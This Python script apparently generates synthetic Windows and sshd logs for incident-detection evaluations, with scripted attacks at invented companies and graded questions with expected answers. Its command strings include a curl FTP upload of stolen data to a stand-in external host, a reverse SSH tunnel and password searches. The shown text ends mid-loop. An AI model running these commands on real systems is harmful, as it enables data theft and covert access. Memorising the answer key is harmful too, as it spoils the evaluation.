#!/usr/bin/env python3
"""Write a third set of synthetic evaluation logs: four working days at four invented companies.

  python3 make_eval_logs_f.py --out data/eval3

lobby_pc      Ostlere Museum, 2026-11-17, 09:00-13:00. A visitor opens the badge printer's help from the sign-in
              screen of OST-LOBBY-1, gets a command prompt out of the help viewer and reads the sign-in program's
              settings. With the badge printing account found there he opens a remote desktop on OST-DESK-03,
              copies an insurance archive from ost-archive and sends it out from the lobby PC with curl.
home_tunnel   Cobbet & Rask Acoustics, 2026-11-18, 08:30-13:00. An engineer's PC, CRA-LAB-11, keeps a reverse SSH
              tunnel to his machine at home. While he is in a workshop somebody comes in through it, searches for
              passwords, goes on to cra-build and cra-depot, and leaves a second tunnel to an address of his own.
locked_files  Tarnbeck Veterinary Supplies, 2026-11-16, 07:30-11:30. A page uploaded to the order portal runs
              commands on TARN-PORTAL. Tools are fetched, the backup server is entered, restore points are deleted
              with PsExec on the file server and three PCs, and a program then locks their files and leaves notes.
new_branch    Marl & Thwaite Savings, 2026-11-19, 08:00-12:30. Nothing bad: four new PCs are set up from the IT
              desk one after another, the VPN box is exchanged, staff accounts are copied to the branch server,
              the teller service is load-tested, and new staff mistype their first passwords.

Everything is invented; addresses are private or from documentation ranges. Deterministic.
"""
from __future__ import annotations

import argparse
import sys
from datetime import datetime, timedelta
from pathlib import Path

from eval_log import EvalLog, Goal, Host, Part, Scenario, lines_where, problems, time_of, write

S32 = "C:\\Windows\\System32\\"
PF = "C:\\Program Files\\"
PF86 = "C:\\Program Files (x86)\\"
OFFICE = PF + "Microsoft Office\\root\\Office16\\"
SSH = S32 + "OpenSSH\\ssh.exe"
SCP = S32 + "OpenSSH\\scp.exe"
POWERSHELL = S32 + "WindowsPowerShell\\v1.0\\powershell.exe"
DEFENDER = "C:\\ProgramData\\Microsoft\\Windows Defender\\"
SYSTEM, NETWORK = "NT AUTHORITY\\SYSTEM", "NT AUTHORITY\\NETWORK SERVICE"
BROWSERS = {"edge": PF86 + "Microsoft\\Edge\\Application\\msedge.exe", "firefox": PF + "Mozilla Firefox\\firefox.exe",
            "chrome": PF + "Google\\Chrome\\Application\\chrome.exe"}
RUNNING = {  # what every Windows host has running before the window: key -> (program, account)
    "services": (S32 + "services.exe", SYSTEM), "System": ("System", SYSTEM), "winlogon": (S32 + "winlogon.exe", SYSTEM),
    "dns": (S32 + "svchost.exe", NETWORK), "rdp": (S32 + "svchost.exe", NETWORK),
    "dcom": (S32 + "svchost.exe", SYSTEM), "sched": (S32 + "svchost.exe", SYSTEM), "update": (S32 + "svchost.exe", SYSTEM),
    "lsass": (S32 + "lsass.exe", SYSTEM), "spooler": (S32 + "spoolsv.exe", SYSTEM),
    "index": (S32 + "SearchIndexer.exe", SYSTEM), "defender": (DEFENDER + "Platform\\4.18.26090.5-0\\MsMpEng.exe", SYSTEM)}
DLLS = ["propsys.dll", "WindowsCodecs.dll", "DWrite.dll", "winmm.dll", "cryptnet.dll", "ncrypt.dll", "TextShaping.dll",
        "msftedit.dll", "dbghelp.dll", "mfplat.dll", "wlanapi.dll", "netprofm.dll", "uiautomationcore.dll", "dxgi.dll"]
SYS_DLLS = ["wbemcomn.dll", "wuapi.dll", "taskschd.dll", "esent.dll", "bcryptprimitives.dll", "webio.dll", "winhttp.dll",
            "cabinet.dll", "mskeyprotect.dll", "dhcpcsvc.dll"]
USER_BITS = [("RuntimeBroker.exe", "-Embedding"), ("smartscreen.exe", "-Embedding"),
             ("dllhost.exe", "/Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}"),
             ("backgroundTaskHost.exe", "-ServerName:ShellFeedsUI.AppX88fpyyrd21w8wqe62wzsjh5agex7tf1e.mca")]
SYS_BITS = [("taskhostw.exe", "", "sched"), ("sppsvc.exe", "", "services"),
            ("SearchFilterHost.exe", "0 812 816 824 8192", "index"),
            ("SearchProtocolHost.exe", "Global\\UsGthrFltPipeMssGthrPipe_ 1 -2147483646", "index"),
            ("wbem\\WmiPrvSE.exe", "-secured -Embedding", "dcom")]


class Site:
    """What the ordinary work at one company looks like."""

    def __init__(self, domain: str, dns: str, files: str, mail: tuple, mailer: str, web: list, updates: str, browser: str,
                 app: str, app_net: tuple, docs: list[str]):
        self.domain, self.dns, self.files, self.mail, self.mailer = domain, dns, files, mail, mailer
        self.web, self.updates, self.browser, self.app, self.app_net, self.docs = web, updates, browser, app, app_net, docs


class Desk:
    """One Windows host and its user. Processes go by a key; nothing can act before it was started."""

    def __init__(self, log: EvalLog, site: Site, name: str, ip: str, user: str = ""):
        self.log, self.site, self.host, self.ip = log, site, Host(name, ip), ip
        self.user = user if "\\" in user else f"{site.domain}\\{user}"
        self.home = f"C:\\Users\\{self.user.split(chr(92))[1]}\\"
        self.procs: dict[str, tuple] = {}
        self.here: list[tuple] = []
        self.pids = {4}
        for key, (image, account) in RUNNING.items():
            self.run(key, image, account)
        log.pids[(name, "System")] = 4

    def run(self, key: str, image: str, user: str = "") -> None:
        """A program that was started before the window."""
        self._number(key)
        self.procs[key] = (image, user or self.user, datetime.min)

    def _number(self, key: str) -> None:
        """A process id that no other process of this host has."""
        k = (self.host.name, key)
        while self.log.pid(k) in self.pids:
            del self.log.pids[k]
        self.pids.add(self.log.pid(k))

    def start(self, t: datetime, image: str, args: str = "", by: str = "explorer", key: str = "", user: str = "",
              cmd: str = "") -> str:
        key = key or f"p{len(self.procs)}"
        parent, owner, since = self.procs[by]
        assert since < t, (self.host.name, by, t)
        user = user or (self.user if by == "dcom" else owner)
        self._number(key)
        self.procs[key] = (image, user, t)
        self.log.process(t, self.host, user, image, cmd or f'"{image}" {args}'.rstrip(), parent, (self.host.name, key),
                         (self.host.name, by))
        return key

    def _who(self, t: datetime, key: str) -> tuple[str, str]:
        image, user, since = self.procs[key]
        assert since < t, (self.host.name, key, t)
        return user, image

    def net(self, t: datetime, key: str, dst: str, port: int) -> str:
        """Returns the source port, so that the sshd lines of the other end can show the same."""
        self.log.connect(t, self.host, *self._who(t, key), dst, port, (self.host.name, key))
        return dict(self.log.items[-1][3])["SourcePort"]

    def load(self, t: datetime, key: str, dll: str, signed: bool = True) -> None:
        self.log.dll(t, self.host, *self._who(t, key), dll, (self.host.name, key), signed)

    def make(self, t: datetime, key: str, path: str) -> None:
        self.log.file(t, self.host, *self._who(t, key), path, (self.host.name, key))

    def present(self, t: datetime) -> bool:
        return any(a <= t <= b for a, b in self.here)

    def doc(self, ext: str = "") -> str:
        rng = self.log.rng
        return f"{rng.choice(self.site.docs)}-{rng.randrange(100, 999)}.{ext or rng.choice(['docx', 'xlsx', 'pdf'])}"

    def sign_in(self, t: datetime | None) -> None:
        """The user's session with its usual programs; t None: it was there before the window."""
        site = self.site
        usual = [("browser", BROWSERS[site.browser]), ("mail", site.mailer), ("app", site.app)]
        if t is None:
            for key, image in [("explorer", "C:\\Windows\\explorer.exe")] + usual:
                self.run(key, image)
            return
        self.start(t, S32 + "userinit.exe", by="winlogon", key="userinit", user=self.user)
        self.start(t + timedelta(seconds=1.4), "C:\\Windows\\explorer.exe", by="userinit", key="explorer")
        for n, (key, image) in enumerate(usual):
            self.start(t + timedelta(seconds=35 + 41 * n + self.log.rng.random() * 20), image, key=key)

    def workday(self, begin: datetime, end: datetime, here: list[tuple] = (), pace: tuple = (45, 150),
                files_until: datetime | None = None) -> None:
        """Ordinary activity; the user's share of it only while he is there."""
        rng = self.log.rng
        self.here = list(here)
        if here:
            self.sign_in(here[0][0] if here[0][0] > begin else None)
        ready = here[0][0] + timedelta(minutes=3) if here else end
        t = begin + timedelta(seconds=rng.uniform(2, 90))
        while t < end - timedelta(seconds=15):
            if self.present(t) and t >= ready and rng.random() < 0.78:
                self._user_act(t, files_until is None or t < files_until)
            else:
                self._system_act(t)
            t += timedelta(seconds=rng.uniform(*pace))

    def _user_act(self, t: datetime, files: bool) -> None:
        rng, site, later = self.log.rng, self.site, lambda s: t + timedelta(seconds=s + rng.random())
        kind = rng.choices(["web", "mail", "app", "share", "dll", "child", "bit", "doc", "download", "cache", "save"],
                           [26, 11, 12, 8, 13, 6, 7, 6 * files, 3 * files, 6, 6 * files])[0]
        if kind == "web":
            for k in range(rng.choice([1, 1, 2])):
                self.net(later(k), "browser", *rng.choice(site.web))
        elif kind == "mail":
            self.net(t, "mail", *site.mail)
        elif kind == "app":
            self.net(t, "app", *site.app_net)
        elif kind == "share":
            self.net(t, "System", site.files, 445)
        elif kind == "dll":
            self.load(t, rng.choice(["browser", "mail", "app", "explorer"]), S32 + rng.choice(DLLS))
        elif kind == "child":
            self.start(t, BROWSERS[site.browser], f"--type={rng.choice(['renderer', 'utility', 'gpu-process'])} "
                       f"--lang=en-US --field-trial-handle={rng.randrange(1500, 2900)}", by="browser")
        elif kind == "bit":
            name, args = rng.choice(USER_BITS)
            self.start(t, S32 + name, args, by="dcom")
        elif kind == "doc":
            word = rng.random() < 0.5
            name = self.doc("docx" if word else "xlsx")
            key = self.start(t, OFFICE + ("WINWORD.EXE" if word else "EXCEL.EXE"), f'"{self.home}Documents\\{name}"')
            self.make(later(2), key, f"{self.home}Documents\\~${name}")
            self.load(later(1), key, OFFICE + ("wwlib.dll" if word else "xlintl32.dll"))
        elif kind == "download":
            self.make(t, "browser", f"{self.home}Downloads\\{self.doc('pdf')}")
        elif kind == "cache":
            self.make(t, "browser", f"{self.home}AppData\\Local\\Temp\\{rng.randrange(16**8):08x}.tmp")
        else:
            self.make(t, rng.choice(["app", "mail"]), f"{self.home}Documents\\{self.doc()}")

    def _system_act(self, t: datetime) -> None:
        rng = self.log.rng
        kind = rng.choices(["dns", "ldap", "dll", "bit", "scan", "update", "cab", "prefetch", "signatures"],
                           [26, 10, 20, 14, 8, 6, 4, 8, 4])[0]
        if kind == "dns":
            self.net(t, "dns", self.site.dns, 53)
        elif kind == "ldap":
            self.net(t, "lsass", self.site.dns, rng.choice([88, 389]))
        elif kind == "dll":
            self.load(t, rng.choice(["sched", "update", "dcom", "index", "defender"]), S32 + rng.choice(SYS_DLLS))
        elif kind == "bit":
            name, args, by = rng.choice(SYS_BITS)
            self.start(t, S32 + name, args, by=by, user=SYSTEM)
        elif kind == "scan":
            self.make(t, "defender", f"{DEFENDER}Scans\\History\\Results\\Quick\\{rng.randrange(16**8):08X}.bin")
        elif kind == "update":
            self.net(t, "update", self.site.updates, 443)
        elif kind == "cab":
            self.make(t, "update", f"C:\\Windows\\SoftwareDistribution\\Download\\{rng.randrange(16**8):08x}.cab")
        elif kind == "prefetch":
            self.make(t, "sched", f"C:\\Windows\\Prefetch\\{rng.choice(['SVCHOST', 'DLLHOST', 'TASKHOSTW'])}.EXE-"
                                  f"{rng.randrange(16**8):08X}.pf")
        else:
            self.start(t, DEFENDER + "Platform\\4.18.26090.5-0\\MpCmdRun.exe", "SignatureUpdate -ScheduleJob",
                       by="defender")


def clock(log: EvalLog, text: str) -> datetime:
    """"9:05" or "9:05:12.5" on the log's day."""
    h, m, *s = text.split(":")
    return log.at(int(h), int(m), float(s[0]) if s else 0.0)


def ssh(log: EvalLog, when: str, server: Host, user: str, src: Desk | str, minutes: float, how: str = "publickey",
        fails: int = 0, by: str = "shell", image: str = SSH, args: str = "", tty: bool = True) -> str:
    """One SSH session as both ends record it. From a Desk its program starts and connects first.
    Returns the key of that program."""
    t, key = clock(log, when), ""
    rng = log.rng
    if isinstance(src, Desk):
        if by == "shell" and by not in src.procs:
            src.start(t - timedelta(seconds=14), POWERSHELL, "-NoLogo", key="shell")
        key = src.start(t - timedelta(seconds=1.5), image, by=by, cmd=f"{image.split(chr(92))[-1]} " +
                        (args or f"{user}@{server.ip}"))
        ip, port = src.ip, src.net(t - timedelta(seconds=1), key, server.ip, 22)
    else:
        ip, port = src, str(log.port())
    for _ in range(fails):
        t += timedelta(seconds=rng.uniform(3, 6))
        log.sshd(t, server, f"Failed password for {user} from {ip} port {port} ssh2")
    if fails:
        t += timedelta(seconds=rng.uniform(4, 9))
    log.sshd(t, server, f"Accepted {how} for {user} from {ip} port {port} ssh2")
    if tty:
        uid = 1000 + sum(map(ord, user)) % 400
        log.sshd(t, server, f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by (uid=0)")
    log.sshd(t + timedelta(minutes=minutes), server, f"Received disconnect from {ip} port {port}:11: disconnected by user")
    if tty:
        log.sshd(t + timedelta(minutes=minutes), server, f"Disconnected from user {user} {ip} port {port}")
    return key


def mistype(log: EvalLog, when: str, server: Host, wrong: str, src: Desk) -> None:
    """Somebody misspells his own user name and gives up at once."""
    t = clock(log, when)
    key = src.start(t - timedelta(seconds=1.5), SSH, cmd=f"ssh.exe {wrong}@{server.ip}", by="shell")
    port = src.net(t - timedelta(seconds=1), key, server.ip, 22)
    log.sshd(t, server, f"Invalid user {wrong} from {src.ip} port {port}")
    log.sshd(t + timedelta(seconds=5), server, f"Connection closed by invalid user {wrong} {src.ip} port {port} [preauth]")


def job(log: EvalLog, server: Host, user: str, ip: str, first: str, until: str, every: float) -> None:
    """An account that a machine uses every so many minutes, with a key."""
    t = clock(log, first)
    while t < clock(log, until):
        ssh(log, f"{t.hour}:{t.minute}:{t.second}", server, user, ip, log.rng.uniform(0.05, 0.6), tty=False)
        t += timedelta(minutes=every, seconds=log.rng.uniform(-20, 20))


def once(log: EvalLog, things: list[tuple]) -> None:
    """Ordinary programs seen once: (desk, time, parent key, program, arguments, then what it does:
    ("load" | "make", path) or ("net", address, port))."""
    for desk, when, by, image, args, *acts in things:
        t = clock(log, when)
        assert desk.present(t) or desk.procs[by][1] != desk.user, (desk.host.name, when, "nobody there")
        key = desk.start(t, image, args, by=by)
        for n, (what, *rest) in enumerate(acts):
            getattr(desk, what)(t + timedelta(seconds=1.2 + 1.7 * n), key, *rest)


def part(rows: list[dict], marks: list[str], *every: str, any_of: tuple = ()) -> Part:
    """The lines that hold all strings of `every` and, if given, one of `any_of`."""
    return Part(lines_where(rows, lambda r: all(x in r for x in every) and (not any_of or any(x in r for x in any_of))),
                marks)


def lobby_pc(seed: int = 6101) -> Scenario:
    log = EvalLog(seed, datetime(2026, 11, 17))
    at = lambda text: clock(log, text)  # noqa: E731
    site = Site("OSTLERE", "10.121.5.5", "10.121.5.10", ("203.0.113.20", 443),
                PF + "WindowsApps\\OutlookForWindows\\olk.exe", [("203.0.113.31", 443), ("203.0.113.36", 443),
                ("192.0.2.133", 443), ("192.0.2.150", 443), ("203.0.113.9", 80)], "192.0.2.180",
                "edge", PF + "Accessio\\accessio.exe", ("10.121.5.14", 5432),
                ["loan-form", "gallery-rota", "condition-report", "label-text", "school-visit", "object-list", "minutes"])
    lobby = Desk(log, site, "OST-LOBBY-1", "10.121.4.90", "OST-LOBBY-1\\guestdesk")
    front = Desk(log, site, "OST-DESK-03", "10.121.4.33", "h.tamsin")
    cura = Desk(log, site, "OST-CURA-07", "10.121.4.41", "e.lorrimer")
    tech = Desk(log, site, "OST-TECH-01", "10.121.4.12", "j.wickstead")
    archive, web = Host("ost-archive", "10.121.5.60"), Host("ost-web", "10.121.5.61")
    begin, end = at("9:00"), at("13:00")

    # ordinary work
    front.workday(begin, end, [(at("9:04"), at("11:14")), (at("12:21"), end)], (45, 125))
    cura.workday(begin, end, [(at("9:17"), end)], (45, 135))
    tech.workday(begin, end, [(begin, end)], (45, 135))
    lobby.run("explorer", "C:\\Windows\\explorer.exe")
    lobby.workday(begin, end, pace=(100, 300))
    lobby.here = [(begin, end)]
    bell = lobby.start(at("9:02:11"), PF + "GuestBell\\guestbell.exe", "--fullscreen", key="bell")
    visits = ["9:14", "9:31", "9:33", "9:58", "10:05", "10:12", "10:26", "10:41", "10:55", "11:09", "11:18", "12:04",
              "12:11", "12:30", "12:38", "12:52"]
    for n, v in enumerate(visits):
        t = at(v) + timedelta(seconds=log.rng.uniform(0, 50))
        lobby.net(t, bell, "10.121.5.15", 8443)
        lobby.make(t + timedelta(seconds=21), bell, f"C:\\ProgramData\\GuestBell\\badges\\V-{2107 + n}.png")
        lobby.start(t + timedelta(seconds=22), "C:\\Windows\\splwow64.exe", "8192", by=bell)
        lobby.net(t + timedelta(seconds=24), "spooler", "10.121.4.201", 9100)
    for n, when in enumerate(["9:41:20", "11:34:50", "12:33:10"]):
        key = tech.start(at(when), S32 + "mstsc.exe", "/v:10.121.5.10")
        tech.net(at(when) + timedelta(seconds=4), key, "10.121.5.10", 3389)
    job(log, archive, "scanfeed", "10.121.5.18", "9:07:12", "12:58", 21)
    job(log, web, "pagepull", "10.121.5.19", "9:03:40", "12:58", 17)
    ssh(log, "9:48:30", archive, "j.wickstead", tech, 14, "password", fails=1)
    ssh(log, "10:34:05", web, "j.wickstead", tech, 22)
    ssh(log, "12:08:44", web, "j.wickstead", tech, 9)
    ssh(log, "12:36:02", archive, "j.wickstead", tech, 11, "password")
    ssh(log, "10:21:17", web, "c.haddow", "10.121.4.58", 6)
    ssh(log, "11:57:40", web, "m.ferrand", "10.121.7.14", 13)
    mistype(log, "12:07:51", web, "j.wickstaed", tech)
    once(log, [
        (lobby, "9:06:20", "explorer", PF + "Kestrix\\kxtray.exe", "-min", ("load", PF + "Kestrix\\kxstatus.dll")),
        (cura, "9:26:33", "explorer", S32 + "control.exe", "/name Microsoft.Sound"),
        (front, "9:37:12", "explorer", S32 + "SndVol.exe", "-f 48169132"),
        (tech, "9:53:48", "explorer", S32 + "perfmon.exe", "/res", ("load", S32 + "wdc.dll")),
        (cura, "10:06:27", "mail", S32 + "mspaint.exe", f'"{cura.home}Downloads\\case-4-detail.png"'),
        (front, "10:18:09", "explorer", S32 + "charmap.exe", ""),
        (cura, "10:31:55", "browser", cura.home + "Downloads\\LensProfileSetup.exe", "",
         ("make", PF + "LensProfile\\lens24.dat"), ("net", "203.0.113.64", 443)),
        (tech, "10:46:40", "explorer", S32 + "dxdiag.exe", ""),
        (lobby, "10:58:30", "sched", PF86 + "Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe", "/ua /installsource scheduler",
         ("net", "192.0.2.180", 443)),
        (cura, "11:08:14", "explorer", PF + "WindowsApps\\SnippingTool\\SnippingTool.exe", "",
         ("make", cura.home + "Pictures\\Screenshots\\case-4.png")),
        (tech, "11:31:22", "explorer", PF + "7-Zip\\7zFM.exe", f'"{tech.home}Downloads\\projector-firmware.7z"'),
        (cura, "11:45:36", "explorer", S32 + "Magnify.exe", ""),
        (lobby, "12:16:05", "sched", S32 + "tzsync.exe", ""),
        (front, "12:27:49", "explorer", S32 + "DisplaySwitch.exe", "/extend"),
        (front, "12:41:30", "mail", PF + "Adobe\\Acrobat DC\\Acrobat\\Acrobat.exe",
         f'"{front.home}Downloads\\caterer-menu.pdf"'),
        (tech, "12:49:18", "explorer", S32 + "msinfo32.exe", "")])
    tech.net(at("10:49:07"), "browser", "10.121.4.201", 80)
    cura.make(at("12:13:45"), "browser", cura.home + "Downloads\\floor-plan-gallery-3.dwg")
    cura.load(at("11:52:20"), "explorer", PF + "RawThumbs\\rawthumb64.dll", signed=False)

    # the visitor
    hh = lobby.start(at("11:21:40.6"), "C:\\Windows\\hh.exe", by=bell,
                     cmd='hh.exe "C:\\Program Files\\GuestBell\\help\\badge.chm"')
    prompt = lobby.start(at("11:23:05.2"), S32 + "cmd.exe", by=hh)
    for when, name, args in [("11:23:31", "whoami.exe", "/all"), ("11:23:52", "ipconfig.exe", "/all"),
                             ("11:24:37", "net.exe", "view"),
                             ("11:25:48", "notepad.exe", "C:\\ProgramData\\GuestBell\\guestbell.ini")]:
        lobby.start(at(when), S32 + name, cmd=f"{name} {args}", by=prompt)
    for when, ip in [("11:27:22", cura.ip), ("11:28:36", front.ip)]:
        rdp = lobby.start(at(when), S32 + "mstsc.exe", cmd=f"mstsc.exe /v:{ip}", by=prompt)
        lobby.net(at(when) + timedelta(seconds=3), rdp, ip, 3389)
    ghost = "OSTLERE\\badgeprn"
    front.start(at("11:29:17"), S32 + "userinit.exe", by="winlogon", key="userinit2", user=ghost)
    front.start(at("11:29:18.6"), "C:\\Windows\\explorer.exe", by="userinit2", key="explorer2")
    front.start(at("11:29:21"), S32 + "rdpclip.exe", cmd="rdpclip", by="rdp", user=ghost)
    front.net(at("11:31:40"), "System", site.files, 445)
    front.start(at("11:32:26"), S32 + "notepad.exe", "\\\\10.121.5.10\\registry\\loans\\archive-login.txt", by="explorer2")
    front.start(at("11:35:10"), S32 + "cmd.exe", by="explorer2", key="cmd2")
    ssh(log, "11:36:04", archive, "vitrine", front, 7, "password", fails=1, by="cmd2")
    copy = ssh(log, "11:44:31", archive, "vitrine", front, 1.1, "password", by="cmd2", image=SCP, tty=False,
               args="vitrine@10.121.5.60:/srv/loans/insurance_2026.tar C:\\Users\\badgeprn\\Documents\\")
    front.make(at("11:44:38"), copy, "C:\\Users\\badgeprn\\Documents\\insurance_2026.tar")
    lobby.make(at("11:48:12"), rdp, "C:\\Users\\guestdesk\\Pictures\\insurance_2026.tar")
    curl = lobby.start(at("11:50:29"), S32 + "curl.exe", by=prompt,
                       cmd="curl.exe -T C:\\Users\\guestdesk\\Pictures\\insurance_2026.tar ftp://203.0.113.77/in/")
    lobby.net(at("11:50:30"), curl, "203.0.113.77", 21)
    lobby.net(at("11:50:31"), curl, "203.0.113.77", 50214)

    rows = log.rows()
    parts = {
        "escape": part(rows, ["hh.exe"], "OST-LOBBY-1", "EventID=1 ", "hh.exe"),
        "tools": part(rows, ["whoami", "ipconfig", "guestbell.ini"], "OST-LOBBY-1", "EventID=1 ",
                      any_of=("whoami", "ipconfig", "guestbell.ini")),
        "hop": part(rows, ["mstsc.exe"], "OST-LOBBY-1", "mstsc.exe", "10.121.4.33"),
        "desk_session": part(rows, ["rdpclip", "archive-login.txt"], "badgeprn", any_of=("rdpclip", "archive-login.txt")),
        "archive_login": part(rows, ["vitrine"], "ost-archive sshd", "for vitrine from"),
        "fetch": part(rows, ["scp.exe"], "OST-DESK-03", "scp.exe"),
        "upload": part(rows, ["curl.exe", "203.0.113.77"], "203.0.113.77"),
    }
    goals = [
        Goal("lobby-badge-account-f", "value", "The account badgeprn exists only to print visitor badges. What has it been "
             "doing today?",
             "It was used for a remote desktop session on OST-DESK-03 from 11:29, read archive-login.txt on the file share "
             "and then ran ssh and scp to ost-archive (10.121.5.60), copying insurance_2026.tar. None of it is printing.",
             ["desk_session", "fetch"], value="badgeprn"),
        Goal("lobby-tar-f", "value", "Trace insurance_2026.tar for me: where was it taken from, and where did it end up?",
             "scp.exe on OST-DESK-03 copied it from ost-archive (10.121.5.60) at 11:44; at 11:48 it was on OST-LOBBY-1 "
             "(through the remote desktop), and at 11:50 curl.exe sent it to 203.0.113.77 by FTP.",
             ["fetch", "upload"], value="insurance_2026.tar"),
        Goal("lobby-screen-f", "open", "Reception found the visitor sign-in screen pushed aside shortly before noon. How "
             "did someone get past it, and what did they look at on that PC?",
             "The sign-in program started the help viewer hh.exe at 11:21, which started cmd.exe at 11:23; from there "
             "whoami, ipconfig, net view and notepad with guestbell.ini were run.", ["escape", "tools"]),
        Goal("lobby-left-building-f", "open", "Has any museum data been sent out to the internet that should have stayed "
             "here?", "Yes: OST-LOBBY-1 uploaded insurance_2026.tar with curl.exe to 203.0.113.77 (FTP) at 11:50.",
             ["upload"]),
        Goal("lobby-route-f", "cross", "Reconstruct the route from the lobby to the archive server: which machines were "
             "passed through, and which account was used at each stop?",
             "From OST-LOBBY-1 (guestdesk) by mstsc.exe to OST-DESK-03 (10.121.4.33) as badgeprn at 11:29, and from there "
             "by ssh to ost-archive as vitrine, with a password, at 11:36 and 11:44.",
             ["hop", "desk_session", "archive_login"]),
        Goal("lobby-anydesk-f", "none", "Head office warns about AnyDesk.exe being abused at other museums. Did it run on "
             "any of our computers?", "No. AnyDesk does not appear on any host; the remote control seen is Windows' own "
             "remote desktop.", value="AnyDesk.exe",
             absent=["anydesk", r"DestinationPort=(6568|7070)\b"], about=["anydesk"]),
    ]
    story = ("A visitor opens the badge printer's help from the sign-in screen of OST-LOBBY-1, gets a command prompt out of "
             "the help viewer and finds the badge printing account badgeprn in the program's settings. With it he opens a "
             "remote desktop on OST-DESK-03 while its user is at lunch, finds the archive's login there, copies "
             "insurance_2026.tar from ost-archive and sends it from the lobby PC to 203.0.113.77 with curl.")
    return Scenario("lobby_pc", story, ("2026-11-17 09:00", "2026-11-17 13:00"), rows, parts, goals)


def home_tunnel(seed: int = 6202) -> Scenario:
    log = EvalLog(seed, datetime(2026, 11, 18))
    at = lambda text: clock(log, text)  # noqa: E731
    site = Site("COBBETRASK", "10.126.1.2", "10.126.1.12", ("10.126.1.25", 993), OFFICE + "OUTLOOK.EXE",
                [("203.0.113.71", 443), ("203.0.113.84", 443), ("192.0.2.137", 443), ("192.0.2.144", 443)], "192.0.2.160",
                "firefox", PF + "Soundbench\\soundbench.exe", ("10.126.1.30", 5053),
                ["horn-test", "baffle-spec", "supplier-quote", "room-response", "sprint-notes", "timesheet", "coil-order"])
    lab = Desk(log, site, "CRA-LAB-11", "10.126.2.11", "i.tennant")
    plan = Desk(log, site, "CRA-PLAN-02", "10.126.2.22", "m.quarles")
    it = Desk(log, site, "CRA-IT-05", "10.126.2.5", "v.osgood")
    build, depot = Host("cra-build", "10.126.3.20"), Host("cra-depot", "10.126.3.24")
    begin, end = at("8:30"), at("13:00")

    # ordinary work
    lab.workday(begin, end, [(at("8:41"), at("10:38")), (at("12:14"), end)], (45, 125))
    plan.workday(begin, end, [(at("8:53"), end)], (45, 130))
    it.workday(begin, end, [(begin, end)], (45, 130))
    ssh(log, "9:02:40", build, "v.osgood", it, 8)
    ssh(log, "9:14:20", build, "i.tennant", lab, 36)
    ssh(log, "12:21:08", build, "i.tennant", lab, 24)
    ssh(log, "10:15:33", build, "v.osgood", it, 19, "password", fails=1)
    ssh(log, "9:47:10", depot, "v.osgood", it, 12)
    ssh(log, "12:04:26", depot, "v.osgood", it, 7)
    ssh(log, "9:36:48", build, "b.hallam", "10.126.2.47", 11)
    ssh(log, "12:43:15", depot, "t.ashgrove", "10.126.8.3", 5)
    mistype(log, "11:31:17", build, "v.osgod", it)
    job(log, build, "sourcepull", "10.126.1.40", "8:37:05", "12:58", 19)
    job(log, depot, "relbuild", build.ip, "8:44:30", "12:58", 23)
    job(log, depot, "depotsnap", "10.126.1.41", "8:33:12", "12:58", 31)
    for when in ["9:24:15", "11:52:40"]:
        key = it.start(at(when), S32 + "mstsc.exe", "/v:10.126.1.12")
        it.net(at(when) + timedelta(seconds=4), key, "10.126.1.12", 3389)
    once(log, [
        (plan, "8:59:21", "explorer", PF + "HeadsetPilot\\hspilot.exe", "--tray",
         ("load", PF + "HeadsetPilot\\hidaudio.dll")),
        (lab, "9:08:44", "explorer", S32 + "odbcad32.exe", ""),
        (lab, "9:27:30", "app", PF + "Soundbench\\tools\\ffmpeg.exe", "-i horn-sweep.wav horn-sweep.flac",
         ("make", lab.home + "Documents\\horn-sweep.flac")),
        (plan, "9:41:52", "explorer", PF + "Windows Media Player\\wmplayer.exe", ""),
        (it, "9:56:18", "explorer", S32 + "mmc.exe", "devmgmt.msc"),
        (lab, "10:09:36", "explorer", PF + "Interlace\\dpinst64.exe", "/q /path usb-probe",
         ("make", "C:\\Windows\\System32\\DriverStore\\FileRepository\\ilprobe.inf")),
        (plan, "10:22:07", "mail", PF + "IrfanView\\i_view64.exe", f'"{plan.home}Downloads\\stand-layout.png"'),
        (it, "10:41:29", "explorer", S32 + "SystemPropertiesAdvanced.exe", ""),
        (plan, "10:57:43", "dcom", PF + "WindowsApps\\Microsoft.WindowsCalculator\\CalculatorApp.exe", ""),
        (it, "11:16:11", "explorer", S32 + "eventvwr.exe", ""),
        (plan, "11:27:35", "explorer", S32 + "psr.exe", ""),
        (it, "11:47:02", "explorer", PF86 + "WinDirStat\\windirstat.exe", ""),
        (plan, "12:09:54", "browser", PF86 + "RailTimes\\railtimes.exe", "--open trade-fair", ("net", "203.0.113.90", 443)),
        (lab, "12:26:20", "sched", PF + "Interlace\\ilupdate.exe", "/silent", ("net", "203.0.113.102", 443)),
        (plan, "12:38:46", "explorer", S32 + "dccw.exe", ""),
        (it, "12:48:13", "explorer", S32 + "colorcpl.exe", "")])
    sftp = plan.start(at("10:49:12"), S32 + "OpenSSH\\sftp.exe", cmd="sftp.exe parts@192.0.2.140")
    plan.net(at("10:49:13"), sftp, "192.0.2.140", 22)
    it.net(at("11:05:31"), "browser", "10.126.0.2", 80)
    plan.make(at("11:41:08"), "browser", plan.home + "Downloads\\trade-fair-badge.zip")
    plan.load(at("9:18:27"), "explorer", PF + "WaveThumbs\\wavethumb.dll", signed=False)

    # the tunnel home: dialled again whenever it drops
    me = lab.home
    loop = lab.start(at("8:45:30"), S32 + "cmd.exe", cmd=f'cmd.exe /c "{me}Scripts\\evening.cmd"')
    for when in ["8:45:31", "10:24:06", "12:36:49"]:
        tunnel = lab.start(at(when), SSH, cmd="ssh.exe -N -R 4100:10.126.2.11:3389 ivo@203.0.113.58 -p 443", by=loop)
        lab.net(at(when) + timedelta(seconds=1), tunnel, "203.0.113.58", 443)
        if when.startswith("10"):  # somebody comes in through this one
            lab.net(at("11:03:12"), tunnel, lab.ip, 3389)
    # the stranger on CRA-LAB-11
    lab.start(at("11:03:17"), S32 + "rdpclip.exe", cmd="rdpclip", by="rdp", user=lab.user)
    lab.start(at("11:03:18"), S32 + "TSTheme.exe", "-Embedding", by="dcom")
    lab.start(at("11:05:30"), POWERSHELL, key="shell2")
    lab.start(at("11:06:12"), S32 + "findstr.exe", by="shell2", cmd=f"findstr.exe /s /i /m password {me}Documents\\*.txt")
    lab.start(at("11:08:44"), S32 + "notepad.exe", by="shell2", cmd=f"notepad.exe {me}Documents\\servers.txt")
    ssh(log, "11:12:05", build, "i.tennant", lab, 22, by="shell2")
    port = log.port()
    for s in (0, 5):
